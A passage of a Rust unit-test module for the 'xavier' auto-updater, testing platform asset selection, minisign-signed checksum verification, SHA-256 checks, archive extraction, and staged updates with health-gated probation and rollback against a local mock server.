                name: "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz.sha256".to_string(),
                browser_download_url: "https://example.com/linux.tar.gz.sha256".to_string(),
            },
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-pc-windows-msvc.zip".to_string(),
                browser_download_url: "https://example.com/win.zip".to_string(),
            },
            GitHubReleaseAsset {
                name: "SHA256SUMS.txt".to_string(),
                browser_download_url: "https://example.com/SHA256SUMS.txt".to_string(),
            },
        ];

        let linux = select_platform_asset(&assets, "x86_64-unknown-linux-gnu").unwrap();
        assert_eq!(linux.name, "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz");
        assert!(
            find_signed_checksum_assets(&assets).is_none(),
            "an unsigned manifest or a sidecar must not be accepted"
        );

        let win = select_platform_asset(&assets, "x86_64-pc-windows-msvc").unwrap();
        assert_eq!(win.name, "xavier-v0.2.25-x86_64-pc-windows-msvc.zip");

        assert!(select_platform_asset(&assets, "riscv64-unknown-linux-gnu").is_none());
    }

    const TEST_PUBLIC_KEY: &str = "RWSvEc3n5xnzATDojkjhyiUMttu3fGb8S5x8JLHDNPJMmYAluwnJskoB";
    const OTHER_PUBLIC_KEY: &str = "RWRr+hf4HKjN5LRUSf2oMog0LkRQn8xJWtBo5V88LqEFp5MeeL/HH13h";
    const TEST_SUMS: &str = "abc123  xavier-v1.0.0-x86_64-unknown-linux-gnu.tar.gz\n";
    const TEST_SIGNATURE: &str = "untrusted comment: signature from minisign secret key
RUSvEc3n5xnzAVhJ0KSgT3cMQR87QCxQJoWgQoyWrndelCaJ3BxV7kDECAAWUjDsgL0qHYgZkn76UrRi/SjMWELyUwcaLvlhIQE=
trusted comment: timestamp:1796069099\tfile:sums.txt\thashed
DmDUXb1sl8YPlkMZtHiHdTKX9a1aat+k0PQ1mOQ0bUEUbByLs3GTPck+N9fD3A3ZZ9mkIDnMLVvJ1+QdaaWzAw==
";

    #[test]
    fn signed_checksums_accept_valid_signature() {
        verify_signed_checksums(TEST_SUMS.as_bytes(), TEST_SIGNATURE, TEST_PUBLIC_KEY)
            .expect("valid signature");
    }

    #[test]
    fn signed_checksums_reject_tampered_manifest() {
        let tampered = TEST_SUMS.replace("abc123", "abc124");
        assert!(
            verify_signed_checksums(tampered.as_bytes(), TEST_SIGNATURE, TEST_PUBLIC_KEY).is_err()
        );
    }

    #[test]
    fn signed_checksums_reject_wrong_key_and_garbage_signature() {
        assert!(
            verify_signed_checksums(TEST_SUMS.as_bytes(), TEST_SIGNATURE, OTHER_PUBLIC_KEY)
                .is_err()
        );
        assert!(verify_signed_checksums(TEST_SUMS.as_bytes(), "", TEST_PUBLIC_KEY).is_err());
    }

    #[test]
    fn signed_checksum_assets_require_signature() {
        let asset = |name: &str| GitHubReleaseAsset {
            name: name.to_string(),
            browser_download_url: format!("https://example.com/{name}"),
        };
        let unsigned = vec![asset("SHA256SUMS.txt")];
        assert!(find_signed_checksum_assets(&unsigned).is_none());
        let signed = vec![asset("SHA256SUMS.txt"), asset("SHA256SUMS.txt.minisig")];
        let (sums, sig) = find_signed_checksum_assets(&signed).unwrap();
        assert_eq!(sums.name, "SHA256SUMS.txt");
        assert_eq!(sig.name, "SHA256SUMS.txt.minisig");
    }

    #[test]
    fn release_public_key_is_well_formed() {
        assert!(minisign_verify::PublicKey::from_base64(RELEASE_SIGNING_PUBLIC_KEY).is_ok());
    }

    #[test]
    fn test_modalidad_b_sha256_fail_closed() {
        let payload = b"xavier-binary-payload";
        let mut hasher = Sha256::new();
        hasher.update(payload);
        let valid_hex: String = hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect();

        assert!(verify_sha256_bytes(payload, &valid_hex).is_ok());

        let wrong_hex = "0".repeat(64);
        let err = verify_sha256_bytes(payload, &wrong_hex).unwrap_err();
        assert!(err.to_string().contains("SHA-256 mismatch"));

        let invalid_fmt = verify_sha256_bytes(payload, "not-a-hash").unwrap_err();
        assert!(invalid_fmt.to_string().contains("invalid expected SHA-256"));

        let sums_txt = format!(
            "{}  xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz\n",
            valid_hex
        );
        assert_eq!(
            parse_sha256_for_asset(&sums_txt, "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz")
                .unwrap(),
            valid_hex
        );
        assert!(parse_sha256_for_asset(&sums_txt, "missing.tar.gz").is_err());
    }

    #[test]
    fn test_modalidad_b_targz_extraction_and_sha256() {
        use flate2::write::GzEncoder;
        use flate2::Compression;
        use std::io::Write;

        let bin_content = b"#!/bin/sh\necho xavier 0.2.25\n";
        let mut tar_buf = Vec::new();
        let mut header = [0u8; 512];
        let name = b"xavier";
        header[..name.len()].copy_from_slice(name);
        let size_oct = format!("{:011o}\0", bin_content.len());
        header[124..136].copy_from_slice(size_oct.as_bytes());
        header[156] = b'0';
        // Compute ustar checksum
        header[148..156].copy_from_slice(b"        ");
        let csum: u32 = header.iter().map(|&b| b as u32).sum();
        let csum_str = format!("{:06o}\0 ", csum);
        header[148..156].copy_from_slice(csum_str.as_bytes());
        tar_buf.extend_from_slice(&header);
        tar_buf.extend_from_slice(bin_content);
        let pad = (512 - (bin_content.len() % 512)) % 512;
        tar_buf.extend(std::iter::repeat_n(0u8, pad));
        tar_buf.extend(std::iter::repeat_n(0u8, 1024));

        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder.write_all(&tar_buf).unwrap();
        let targz_bytes = encoder.finish().unwrap();

        let mut hasher = Sha256::new();
        hasher.update(&targz_bytes);
        let archive_sha: String = hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect();

        verify_sha256_bytes(&targz_bytes, &archive_sha).unwrap();
        let extracted = extract_binary_from_archive(
            "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz",
            &targz_bytes,
            "xavier",
        )
        .unwrap();
        assert_eq!(extracted, bin_content);
    }

    #[test]
    fn test_with_node_resilience_wiring() {
        let _lock = TEST_ENV_LOCK.blocking_lock();
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        // Safe in unit test scope to verify SlotManager + RollbackSentinel wiring
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        let service = AutoUpdateService::new().with_node_resilience();
        assert!(service.slot_manager().is_some());
        assert!(service.sentinel().is_some());
    }

    #[test]
    fn test_resolve_sentinel_health_port_precedence() {
        let _lock = TEST_ENV_LOCK.blocking_lock();
        let mut env = EnvVarGuard::new();

        env.remove("XAVIER_PORT");
        env.remove("PORT");
        assert_eq!(resolve_sentinel_health_port(), "8006");

        env.set("PORT", "9090");
        assert_eq!(resolve_sentinel_health_port(), "9090");

        env.set("XAVIER_PORT", "   ");
        assert_eq!(resolve_sentinel_health_port(), "9090");

        env.set("XAVIER_PORT", "8111");
        assert_eq!(resolve_sentinel_health_port(), "8111");

        env.set("PORT", "");
        env.set("XAVIER_PORT", "");
        assert_eq!(resolve_sentinel_health_port(), "8006");
    }

    #[test]
    fn test_select_platform_asset_exact_target_and_channel() {
        let _lock = TEST_ENV_LOCK.blocking_lock();
        let mut env = EnvVarGuard::new();

        let assets = vec![
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz.sha256".to_string(),
                browser_download_url: "https://example.com/sha".to_string(),
            },
            GitHubReleaseAsset {
                name: "custom-x86_64-unknown-linux-gnu.tar.gz".to_string(),
                browser_download_url: "https://example.com/custom".to_string(),
            },
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-unknown-linux-gnu-debug.tar.gz".to_string(),
                browser_download_url: "https://example.com/debug".to_string(),
            },
            GitHubReleaseAsset {
                name: "xavier-server-v0.2.25-x86_64-unknown-linux-gnu.tar.gz".to_string(),
                browser_download_url: "https://example.com/server".to_string(),
            },
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz".to_string(),
                browser_download_url: "https://example.com/default".to_string(),
            },
            GitHubReleaseAsset {
                name: "xavier-v0.2.25-x86_64-pc-windows-msvc.zip".to_string(),
                browser_download_url: "https://example.com/win".to_string(),
            },
        ];

        // Default channel prefers standard xavier-v... archive
        env.remove("XAVIER_UPDATE_CHANNEL");
        let default_linux = select_platform_asset(&assets, "x86_64-unknown-linux-gnu").unwrap();
        assert_eq!(
            default_linux.name,
            "xavier-v0.2.25-x86_64-unknown-linux-gnu.tar.gz"
        );

        // Server channel prefers xavier-server-v... archive
        env.set("XAVIER_UPDATE_CHANNEL", "server");
        let server_linux = select_platform_asset(&assets, "x86_64-unknown-linux-gnu").unwrap();
        assert_eq!(
            server_linux.name,
            "xavier-server-v0.2.25-x86_64-unknown-linux-gnu.tar.gz"
        );

        // Partial target substring must never match
        assert!(select_platform_asset_for_channel(&assets, "linux-gnu", None).is_none());
        assert!(
            select_platform_asset_for_channel(&assets[..3], "x86_64-unknown-linux-gnu", None)
                .is_none()
        );

        // Exact Windows zip matches
        let win =
            select_platform_asset_for_channel(&assets, "x86_64-pc-windows-msvc", None).unwrap();
        assert_eq!(win.name, "xavier-v0.2.25-x86_64-pc-windows-msvc.zip");
    }

    #[tokio::test]
    async fn test_apply_silent_update_fails_when_candidate_missing_or_uninitialized() {
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());

        let commit = MainCommitInfo {
            sha: "deadbeef1234567890".to_string(),
            short_sha: "deadbee".to_string(),
            title: "fix: candidate staging guard".to_string(),
            improvements: vec![],
            commit_url: "https://example.com/commit/deadbeef".to_string(),
            author: "SWAL".to_string(),
            date: "2026-11-27T00:00:00Z".to_string(),
        };

        // 1. Candidate path set, but SlotManager/Sentinel missing -> must fail, not mark applied
        let dummy_cand = temp_dir.path().join("candidate");
        fs::write(&dummy_cand, b"#!/bin/sh\nexit 0\n").unwrap();
        env.set("XAVIER_UPDATE_CANDIDATE_PATH", &dummy_cand);

        let uninitialized = AutoUpdateService::with_current_version("0.2.24");
        assert!(uninitialized.apply_silent_update(&commit).await.is_err());
        assert!(get_last_known_sha().is_none());

        // 2. SlotManager/Sentinel initialized, but candidate path does not exist -> must fail
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let resilient =
            AutoUpdateService::with_current_version("0.2.24").with_resilience(slot_mgr, sentinel);

        let missing_cand = temp_dir.path().join("does-not-exist");
        env.set("XAVIER_UPDATE_CANDIDATE_PATH", &missing_cand);
        assert!(resilient.apply_silent_update(&commit).await.is_err());
        assert!(get_last_known_sha().is_none());

        // 3. Failing canary binary -> must fail, not arm probation or persist SHA
        #[cfg(unix)]
        {
            let failing_cand = temp_dir.path().join("failing-cand");
            fs::write(&failing_cand, b"#!/bin/sh\nexit 42\n").unwrap();
            fs::set_permissions(&failing_cand, fs::Permissions::from_mode(0o755)).unwrap();
            env.set("XAVIER_UPDATE_CANDIDATE_PATH", &failing_cand);

            assert!(resilient.apply_silent_update(&commit).await.is_err());
            assert!(get_last_known_sha().is_none());
            assert_eq!(
                resilient.sentinel().unwrap().load_state().status,
                SentinelStatus::Idle
            );
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn test_release_update_defers_notification_until_startup_health_gate_commits() {
        use flate2::write::GzEncoder;
        use flate2::Compression;
        use std::io::Write;
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_HOOK");
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");
        env.remove("XAVIER_UPDATE_CHANNEL");

        // Build a valid .tar.gz containing an executable `xavier` canary script
        let bin_content = b"#!/bin/sh\necho xavier 0.2.25\n";
        let mut tar_buf = Vec::new();
        let mut header = [0u8; 512];
        let name = b"xavier";
        header[..name.len()].copy_from_slice(name);
        let size_oct = format!("{:011o}\0", bin_content.len());
        header[124..136].copy_from_slice(size_oct.as_bytes());
        header[156] = b'0';
        header[148..156].copy_from_slice(b"        ");
        let csum: u32 = header.iter().map(|&b| b as u32).sum();
        let csum_str = format!("{:06o}\0 ", csum);
        header[148..156].copy_from_slice(csum_str.as_bytes());
        tar_buf.extend_from_slice(&header);
        tar_buf.extend_from_slice(bin_content);
        let pad = (512 - (bin_content.len() % 512)) % 512;
        tar_buf.extend(std::iter::repeat_n(0u8, pad));
        tar_buf.extend(std::iter::repeat_n(0u8, 1024));

        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder.write_all(&tar_buf).unwrap();
        let targz_bytes = encoder.finish().unwrap();

        let mut hasher = Sha256::new();
        hasher.update(&targz_bytes);
        let archive_sha: String = hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect();

        let asset_name = format!("xavier-v0.2.25-{}.tar.gz", current_platform_target());
        let sha_sidecar = format!("{}  {}\n", archive_sha, asset_name);
        let test_keys = minisign::KeyPair::generate_unencrypted_keypair().unwrap();
        let sums_signature = minisign::sign(
            Some(&test_keys.pk),
            &test_keys.sk,
            std::io::Cursor::new(sha_sidecar.as_bytes()),
            None,
            None,
        )
        .unwrap()
        .to_string();

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        env.set("XAVIER_PORT", addr.port().to_string());

        let targz_clone = targz_bytes.clone();
        let server_handle = tokio::spawn(async move {
            loop {
                let Ok((mut socket, _)) = listener.accept().await else {
                    break;
                };
                let archive = targz_clone.clone();
                let sha_body = sha_sidecar.clone();
                let sig_body = sums_signature.clone();
                tokio::spawn(async move {
                    let mut buf = [0u8; 2048];
                    let n = socket.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let path = req
                        .lines()
                        .next()
                        .and_then(|l| l.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, body): (&str, Vec<u8>) = if path == "/SHA256SUMS.txt" {
                        ("200 OK", sha_body.into_bytes())
                    } else if path == "/SHA256SUMS.txt.minisig" {
                        ("200 OK", sig_body.into_bytes())
                    } else if path == "/asset.tar.gz" {
                        ("200 OK", archive)
                    } else if path == "/health" {
                        ("200 OK", b"ok".to_vec())
                    } else {
                        ("404 Not Found", b"not found".to_vec())
                    };
                    let resp_header = format!(
                        "HTTP/1.1 {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        status,
                        body.len()
                    );
                    let _ = socket.write_all(resp_header.as_bytes()).await;
                    let _ = socket.write_all(&body).await;
                });
            }
        });

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        fs::write(slot_mgr.active_binary_path(), b"#!/bin/sh\necho v0.2.24\n").unwrap();
        fs::set_permissions(
            slot_mgr.active_binary_path(),
            fs::Permissions::from_mode(0o755),
        )
        .unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("update_sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });

        let service = AutoUpdateService::with_current_version("0.2.24")
            .with_resilience(slot_mgr.clone(), sentinel.clone())
            .with_release_public_key(test_keys.pk.to_base64());

        let base_url = format!("http://127.0.0.1:{}", addr.port());
        let release = GitHubRelease {
            tag_name: "v0.2.25".to_string(),
            html_url: "https://example.com/releases/v0.2.25".to_string(),
            body: Some("- Added deferred probation commit notification".to_string()),
            assets: vec![
                GitHubReleaseAsset {
                    name: asset_name.clone(),
                    browser_download_url: format!("{}/asset.tar.gz", base_url),
                },
                GitHubReleaseAsset {
                    name: "SHA256SUMS.txt".to_string(),
                    browser_download_url: format!("{}/SHA256SUMS.txt", base_url),
                },
                GitHubReleaseAsset {
                    name: "SHA256SUMS.txt.minisig".to_string(),
                    browser_download_url: format!("{}/SHA256SUMS.txt.minisig", base_url),
                },
            ],
        };

        // 1. apply_release_update stages into Slot B + arms probation, without marking applied/notifying
        let staged_report = service.apply_release_update(&release).await.unwrap();
        assert_eq!(staged_report.status, "staged_probation");
        assert!(!staged_report.applied);
        assert!(!staged_report.notification_sent);
        assert!(get_last_known_sha().is_none());
        assert_eq!(sentinel.load_state().status, SentinelStatus::InProbation);
        assert!(slot_mgr.slot_binary_path(BinarySlot::SlotA).exists());
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        // 2. Post-restart run_startup_check sees InProbation, probes /health, commits & notifies.
        // The restarted process is the candidate binary itself, so its
        // reported version is the candidate tag (#4264 H2 identity).
        let restarted_service = AutoUpdateService::with_current_version("0.2.25")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let commit_report = restarted_service.run_startup_check().await.unwrap();
        assert_eq!(commit_report.status, "updated");
        assert!(commit_report.applied);
        assert!(commit_report.notification_sent);
        assert_eq!(commit_report.current_sha, "v0.2.25");
        assert_eq!(
            commit_report.commit_url,
            "https://example.com/releases/v0.2.25"
        );
        assert_eq!(get_last_known_sha().as_deref(), Some("v0.2.25"));
        assert_eq!(sentinel.load_state().status, SentinelStatus::Committed);

        server_handle.abort();
    }

    #[tokio::test]
    async fn test_run_startup_check_rollback_does_not_redownload() {
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.set("XAVIER_UPDATE_MODE", "release");

        // Bind a closed port so /health immediately fails
        let closed_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let closed_port = closed_listener.local_addr().unwrap().port();
        drop(closed_listener);
        env.set("XAVIER_PORT", closed_port.to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let v1_bytes = b"good v0.2.24";
        fs::write(slot_mgr.active_binary_path(), v1_bytes).unwrap();
        slot_mgr.seed_active_slot_if_missing(None).unwrap();

        let staged_v2 = slot_mgr.stage_binary(b"bad v0.2.25", None).unwrap();
        slot_mgr.atomic_swap(&staged_v2, BinarySlot::SlotB).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("update_sentinel.json"),
            health_gate_duration: Duration::from_millis(120),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation("v0.2.25", "0.2.24", "slot_b", "slot_a")
            .unwrap();

        // Point latest_release_url to an unreachable address; rollback must return early
        // without falling through to run_silent_update_cycle() and re-downloading v0.2.25.
        let service = AutoUpdateService::with_current_version("0.2.24")
            .with_latest_release_url(format!("http://127.0.0.1:{}/unreachable", closed_port))
            .with_resilience(slot_mgr.clone(), sentinel.clone());

        let report = service.run_startup_check().await.unwrap();
        assert_eq!(report.status, "rolled_back");
        assert!(!report.applied);
        assert!(!report.notification_sent);
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        assert_eq!(sentinel.load_state().status, SentinelStatus::RolledBack);
    }
}
